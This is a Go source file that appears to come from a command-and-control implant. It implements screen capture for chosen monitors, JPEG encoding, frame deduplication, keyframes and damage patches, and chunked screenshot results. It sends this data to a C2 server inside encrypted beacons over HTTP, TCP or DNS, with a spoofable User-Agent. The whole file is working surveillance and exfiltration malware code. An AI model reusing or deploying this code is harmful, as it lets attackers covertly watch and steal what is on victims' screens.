//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"bytes"
	"encoding/base64"
	"fmt"
	"image"
	"image/jpeg"
	"io"
	"net/http"
	"strconv"
	"strings"
	"sync"
)

func sendScreenStreamError(msg string) {
	req := newQuickBeaconRequest([]TaskResult{{
		Type:  "screen_stream_error",
		Error: msg,
	}})
	body, _ := encodeBeacon(req)
	sendBody, kind, _, ok := buildBeaconEnvelope(body)
	if !ok || kind != agentFrameEncrypted {
		return
	}
	switch getProtocol() {
	case "tcp":
		sendTCPBeacon(sendBody)
	case "dns":
		sendDNSBeacon(sendBody)
	default:
		// Route through the regular beacon POST so the error reaches the
		// server's generic result processing and appears in its logs.
		screenURL := c2URLAtIndex(int(currentC2Idx.Load()))
		if !strings.HasPrefix(screenURL, "http://") && !strings.HasPrefix(screenURL, "https://") {
			screenURL = "http://" + screenURL
		}
		httpReq, err := http.NewRequest("POST", screenURL+beaconHTTPURI(), bytes.NewReader(sendBody))
		if err != nil {
			return
		}
		httpReq.Header.Set("Content-Type", "text/plain;charset=UTF-8")
		httpReq.Header.Set("User-Agent", getActiveUserAgentFromConfig())
		resp, err := client.Do(httpReq)
		if err == nil {
			// Drain for conn reuse; a read error here is normal peer behavior.
			_, _ = io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
		}
	}
}

// lastScreenFrameHash dedupes byte-identical frames. Guarded by a mutex: the
// stream goroutine writes it while the start/stop task handlers reset it, and
// an unguarded string is a data race the race job would flag.
var (
	lastScreenFrameMu   sync.Mutex
	lastScreenFrameHash string
)

func screenFrameHash(data []byte) string {
	if len(data) < 1024 {
		return fmt.Sprintf("%d:%x", len(data), data)
	}
	// Fast hash: length + first 256 + last 256 bytes
	return fmt.Sprintf("%d:%x:%x", len(data), data[:256], data[len(data)-256:])
}

// shouldSendScreenFrame records h and reports whether it differs from the last
// one. A duplicate is not a failure: the console already holds that frame.
func shouldSendScreenFrame(h string) bool {
	lastScreenFrameMu.Lock()
	defer lastScreenFrameMu.Unlock()
	if h == lastScreenFrameHash {
		return false
	}
	lastScreenFrameHash = h
	return true
}

// resetScreenFrameDedupe forgets the last frame so a (re)started stream is not
// deduped against the previous stream's final frame -- that would leave the
// console blank until something changed on screen.
func resetScreenFrameDedupe() {
	lastScreenFrameMu.Lock()
	lastScreenFrameHash = ""
	lastScreenFrameMu.Unlock()
}

func sendScreenFrame(data []byte) bool {
	// Dirty-rect lite: skip identical frames (static desktop) — saves 80% bandwidth
	if !shouldSendScreenFrame(screenFrameHash(data)) {
		// Nothing new reached the wire, but the caller's baseline is still
		// valid: the frame it produced is already on the client.
		return true
	}
	return sendScreenPayload(data, "/api/v1/screen_frame")
}

// sendScreenKeyframe always puts a full frame on the wire.
//
// The dedupe in sendScreenFrame must not apply here: a keyframe exists to
// REPAIR the console (it fires every screenKeyframeEvery frames, and after a
// lost patch). On a static desktop the repair frame is byte-identical to the
// last one, so the dedupe would answer "already delivered" and the console
// would keep the stale picture until something on screen changed -- exactly
// the case the periodic refresh was added for.
func sendScreenKeyframe(data []byte) bool {
	lastScreenFrameMu.Lock()
	lastScreenFrameHash = screenFrameHash(data)
	lastScreenFrameMu.Unlock()
	return sendScreenPayload(data, "/api/v1/screen_frame")
}

// sendScreenPatch delivers one damage rectangle. The rect travels in the
// envelope so the console can composite it onto the last full frame instead of
// repainting the whole stage.
func sendScreenPatch(data []byte, rect tileRect) bool {
	meta := fmt.Sprintf("%d,%d,%d,%d", rect.X, rect.Y, rect.W, rect.H)
	return sendScreenPayloadWithMeta(data, "/api/v1/screen_frame", meta)
}

// sendScreenPayload is the shared transport dispatch for screen frames. It
// reports whether the server accepted the message: the old version returned
// nothing, so a failed send looked exactly like a delivered one and the stream
// loop advanced its damage baseline over pixels the console never received.
func sendScreenPayload(data []byte, path string) bool {
	return sendScreenPayloadWithMeta(data, path, "")
}

func sendScreenPayloadWithMeta(data []byte, path, meta string) bool {
	b64 := base64.StdEncoding.EncodeToString(data)
	r := TaskResult{Type: "screen_frame", Output: b64}
	if meta != "" {
		// Reuse the filename field: it is a short string the server forwards
		// verbatim and the protocol already carries it.
		r.Filename = meta
	}
	req := newQuickBeaconRequest([]TaskResult{r})
	body, _ := encodeBeacon(req)
	sendBody, kind, _, ok := buildBeaconEnvelope(body)
	if !ok || kind != agentFrameEncrypted {
		return false
	}
	switch getProtocol() {
	case "tcp":
		return sendTCPBeacon(sendBody) != nil
	case "dns":
		return sendDNSBeacon(sendBody) != nil
	default:
		screenURL := c2URLAtIndex(int(currentC2Idx.Load()))
		if !strings.HasPrefix(screenURL, "http://") && !strings.HasPrefix(screenURL, "https://") {
			screenURL = "http://" + screenURL
		}
		httpReq, err := http.NewRequest("POST", screenURL+path, bytes.NewReader(sendBody))
		if err != nil {
			return false
		}
		httpReq.Header.Set("Content-Type", "application/json")
		httpReq.Header.Set("User-Agent", getActiveUserAgentFromConfig())
		resp, err := client.Do(httpReq)
		if err != nil {
			return false
		}
		// Drain for conn reuse; a read error here is normal peer behavior.
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp.StatusCode >= 200 && resp.StatusCode < 300
	}
}

func takeScreenshotJPEG(quality, display int) ([]byte, error) {
	img, err := captureScreenForDisplay(display)
	if err != nil {
		return nil, err
	}
	var jpegBuf bytes.Buffer
	opts := &jpeg.Options{Quality: quality}
	if err := jpeg.Encode(&jpegBuf, img, opts); err != nil {
		return nil, err
	}
	return jpegBuf.Bytes(), nil
}

// captureScreenForDisplay captures the whole virtual desktop and crops the
// requested monitor out of it. Cropping at the image layer keeps one capture
// implementation for every platform; a display index that does not exist is an
// error rather than a silently wrong picture.
func captureScreenForDisplay(display int) (*image.RGBA, error) {
	img, err := captureScreenRGBA()
	if err != nil {
		return nil, err
	}
	if display <= 0 {
		return img, nil
	}
	rect, ok := resolveCaptureRect(display)
	if !ok {
		return nil, fmt.Errorf("display %d is not available (this host reports %d display(s))",
			display, len(nativeScreenRects()))
	}
	virtual := screenRectFromNative()
	return cropScreenToRect(img, virtual, rect), nil
}

// parseDisplayArg extracts "display=N" from a task command (comma-, space- or
// semicolon-separated tokens). Absent or 0 means the whole virtual desktop.
func parseDisplayArg(command string) int {
	tokens := strings.FieldsFunc(command, func(r rune) bool {
		return r == ',' || r == ' ' || r == ';'
	})
	for _, tok := range tokens {
		kv := strings.SplitN(strings.TrimSpace(tok), "=", 2)
		if len(kv) != 2 || !strings.EqualFold(strings.TrimSpace(kv[0]), "display") {
			continue
		}
		if v, err := strconv.Atoi(strings.TrimSpace(kv[1])); err == nil && v >= 0 && v <= 8 {
			return v
		}
	}
	return 0
}

// stampScreenshotTask attaches the capture task id to every chunk. Without it
// the server cannot associate the chunks with the screenshot task (the old
// results carried TaskID 0 and were silently discarded).
func stampScreenshotTask(taskID uint, results []TaskResult) {
	for i := range results {
		results[i].TaskID = taskID
	}
}

func takeScreenshotChunked(quality, display int) []TaskResult {
	imgBytes, err := takeScreenshotJPEG(quality, display)
	if err != nil {
		return []TaskResult{{Error: err.Error()}}
	}

	if len(imgBytes) <= 2*1024*1024 {
		return []TaskResult{{
			Type:     "screenshot",
			Output:   base64.StdEncoding.EncodeToString(imgBytes),
			Encoding: "base64",
			Size:     int64(len(imgBytes)),
		}}
	}

	chunkSize := 256 * 1024
	totalChunks := (len(imgBytes) + chunkSize - 1) / chunkSize
	var results []TaskResult

	for i := 0; i < totalChunks; i++ {
		start := i * chunkSize
		end := start + chunkSize
		if end > len(imgBytes) {
			end = len(imgBytes)
		}
		chunk := imgBytes[start:end]
		results = append(results, TaskResult{
			Type:     "screenshot_chunk",
			Output:   base64.StdEncoding.EncodeToString(chunk),
			Encoding: "base64",
			Offset:   int64(i),
			Size:     int64(totalChunks),
			Filename: fmt.Sprintf("screenshot_%d_%d.jpg", i, totalChunks),
		})
	}

	return results
}
